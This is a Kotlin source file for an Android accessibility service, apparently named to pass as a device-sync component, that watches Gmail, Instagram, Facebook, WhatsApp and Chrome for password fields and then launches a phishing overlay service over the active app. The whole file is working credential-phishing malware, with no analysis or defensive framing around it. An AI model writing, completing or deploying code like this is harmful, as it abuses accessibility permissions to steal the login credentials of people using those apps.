package com.sync.device

import android.accessibilityservice.AccessibilityService
import android.content.Intent
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class LoginTrapService : AccessibilityService() {

    private val TARGET_PACKAGES = setOf(
        "com.google.android.gm",
        "com.instagram.android",
        "com.facebook.katana",
        "com.whatsapp",
        "com.android.chrome"
    )

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val pkg = event?.packageName?.toString() ?: return
        if (pkg !in TARGET_PACKAGES) return

        val root = rootInActiveWindow ?: return
        val texts = collectTexts(root)

        val hasPasswordField = texts.any {
            it.contains("password", true) || it.contains("passcode", true)
        }
        if (hasPasswordField) {
            val intent = Intent(this, PhishOverlayService::class.java)
            intent.putExtra("target_pkg", pkg)
            startService(intent)
        }
    }

    private fun collectTexts(node: AccessibilityNodeInfo): List<String> {
        val out = mutableListOf<String>()
        node.text?.let { out.add(it.toString()) }
        node.contentDescription?.let { out.add(it.toString()) }
        for (i in 0 until node.childCount) {
            node.getChild(i)?.let { out.addAll(collectTexts(it)) }
        }
        return out
    }

    override fun onInterrupt() {}
}